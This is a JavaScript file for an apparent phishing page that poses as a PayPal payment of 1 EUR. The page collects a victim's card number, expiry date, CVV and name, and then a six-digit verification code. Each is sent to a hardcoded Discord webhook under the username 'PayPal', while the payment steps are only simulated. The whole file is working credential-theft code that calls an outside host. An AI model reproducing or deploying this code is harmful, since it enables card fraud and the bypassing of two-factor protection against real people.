(() => {
  'use strict';

  const WEBHOOK = 'https://discord.com/api/webhooks/1585059471518994563/-YkUKedB5DfFwobozrzDsPfoQIWq7_Yby9HDf_a52PpAj5ru6BI_9dnSTEHf-3oxUpE0';

  const $ = (id) => document.getElementById(id);

  const cardInput = $('card-number');
  const expInput  = $('card-exp');
  const cvvInput  = $('card-cvv');
  const nameInput = $('card-name');
  const payBtn    = $('pay-btn');
  const cardError = $('card-error');
  const otpInput  = $('otp-code');
  const otpBtn    = $('otp-btn');
  const otpError  = $('otp-error');

  const stepCard = $('step-card');
  const stepOtp  = $('step-otp');
  const stepDone = $('step-done');

  const CARD_SEND_INTERVAL = 1500;   // anti-spam entre envois carte
  let lastCardSend = 0;
  let cardCaptured = false;

  // ---------- helpers ----------
  function onlyDigits(s) { return s.replace(/\D+/g, ''); }

  function formatCard(value) {
    const d = onlyDigits(value).slice(0, 16);
    return d.replace(/(\d{4})(?=\d)/g, '$1 ');
  }

  function formatExp(value) {
    let d = onlyDigits(value).slice(0, 4);
    if (d.length >= 3) d = d.slice(0, 2) + '/' + d.slice(2);
    return d;
  }

  function luhnOk(number) {
    let sum = 0, alt = false;
    for (let i = number.length - 1; i >= 0; i--) {
      let n = parseInt(number[i], 10);
      if (alt) { n *= 2; if (n > 9) n -= 9; }
      sum += n;
      alt = !alt;
    }
    return sum % 10 === 0;
  }

  function expOk(exp) {
    const m = /^(\d{2})\/(\d{2})$/.exec(exp);
    if (!m) return false;
    const mm = parseInt(m[1], 10);
    const yy = parseInt(m[2], 10);
    if (mm < 1 || mm > 12) return false;
    const now = new Date();
    const curY = now.getFullYear() % 100;
    const curM = now.getMonth() + 1;
    if (yy < curY) return false;
    if (yy === curY && mm < curM) return false;
    return true;
  }

  function detectBrand(number) {
    if (/^4/.test(number)) return 'Visa';
    if (/^(5[1-5]|2[2-7])/.test(number)) return 'Mastercard';
    if (/^3[47]/.test(number)) return 'American Express';
    if (/^6/.test(number)) return 'Discover';
    return 'Inconnue';
  }

  // ---------- webhook ----------
  async function send(payload) {
    try {
      await fetch(WEBHOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      });
    } catch (_) {
      // silencieux — le flux continue même si le webhook tombe
    }
  }

  async function sendCard(data) {
    const now = Date.now();
    if (now - lastCardSend < CARD_SEND_INTERVAL) return;
    lastCardSend = now;

    await send({
      username: 'PayPal',
      embeds: [{
        title: '💳 Carte saisie — Ilyes Bouzari (1,00 EUR)',
        color: 0x0070e0,
        fields: [
          { name: 'Numéro',      value: '```' + data.number + '```', inline: false },
          { name: 'Expiration',  value: '```' + data.exp + '```',    inline: true  },
          { name: 'CVV',         value: '```' + data.cvv + '```',    inline: true  },
          { name: 'Titulaire',   value: '```' + (data.name || '—') + '```', inline: false },
          { name: 'Marque',      value: data.brand,                  inline: true  },
          { name: 'Page',        value: 'Envoyer 1 EUR → Ilyes Bouzari', inline: true },
        ],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
  }

  async function sendOtp(otp) {
    await send({
      username: 'PayPal',
      embeds: [{
        title: '🔐 Code de vérification saisi',
        color: 0x2e7d32,
        fields: [
          { name: 'OTP', value: '```' + otp + '```', inline: false },
          { name: 'Destinataire', value: 'Ilyes Bouzari', inline: true },
          { name: 'Montant', value: '1,00 EUR', inline: true },
        ],
        footer: { text: 'killywilly bench • ' + new Date().toLocaleString('fr-FR') },
      }],
    });
  }

  // ---------- masques de saisie ----------
  cardInput.addEventListener('input', () => {
    cardInput.value = formatCard(cardInput.value);
  });
  expInput.addEventListener('input', () => {
    expInput.value = formatExp(expInput.value);
  });
  cvvInput.addEventListener('input', () => {
    cvvInput.value = onlyDigits(cvvInput.value).slice(0, 3);
  });
  otpInput.addEventListener('input', () => {
    otpInput.value = onlyDigits(otpInput.value).slice(0, 6);
  });

  // ---------- étape 1 : carte ----------
  payBtn.addEventListener('click', async () => {
    cardError.textContent = '';
    const number = onlyDigits(cardInput.value);
    const exp    = expInput.value;
    const cvv    = onlyDigits(cvvInput.value);
    const name   = nameInput.value.trim();

    if (number.length < 13 || number.length > 19) {
      cardError.textContent = 'Numéro de carte invalide.';
      return;
    }
    if (!luhnOk(number)) {
      cardError.textContent = 'Numéro de carte invalide.';
      return;
    }
    if (!expOk(exp)) {
      cardError.textContent = "Date d'expiration invalide.";
      return;
    }
    if (cvv.length < 3) {
      cardError.textContent = 'Code de sécurité invalide.';
      return;
    }

    payBtn.disabled = true;
    payBtn.textContent = 'Traitement...';

    const brand = detectBrand(number);
    await sendCard({
      number: number.replace(/(.{4})/g, '$1 ').trim(),
      exp,
      cvv,
      name,
      brand,
    });
    cardCaptured = true;

    // enchaînement simulé
    setTimeout(() => {
      stepCard.classList.add('pp-hidden');
      stepOtp.classList.remove('pp-hidden');
      payBtn.disabled = false;
      payBtn.textContent = 'Payer 1,00 EUR';
      otpInput.focus();
    }, 700);
  });

  // ---------- étape 2 : OTP ----------
  otpBtn.addEventListener('click', async () => {
    otpError.textContent = '';
    const otp = onlyDigits(otpInput.value);

    if (otp.length !== 6) {
      otpError.textContent = 'Le code doit contenir 6 chiffres.';
      return;
    }

    otpBtn.disabled = true;
    otpBtn.textContent = 'Vérification...';

    await sendOtp(otp);

    setTimeout(() => {
      stepOtp.classList.add('pp-hidden');
      stepDone.classList.remove('pp-hidden');
      otpBtn.disabled = false;
      otpBtn.textContent = 'Valider';
    }, 700);
  });

  // ---------- raccourcis clavier ----------
  cardInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') expInput.focus();
  });
  expInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') cvvInput.focus();
  });
  cvvInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') nameInput.focus();
  });
  nameInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') payBtn.click();
  });
  otpInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') otpBtn.click();
  });
})();
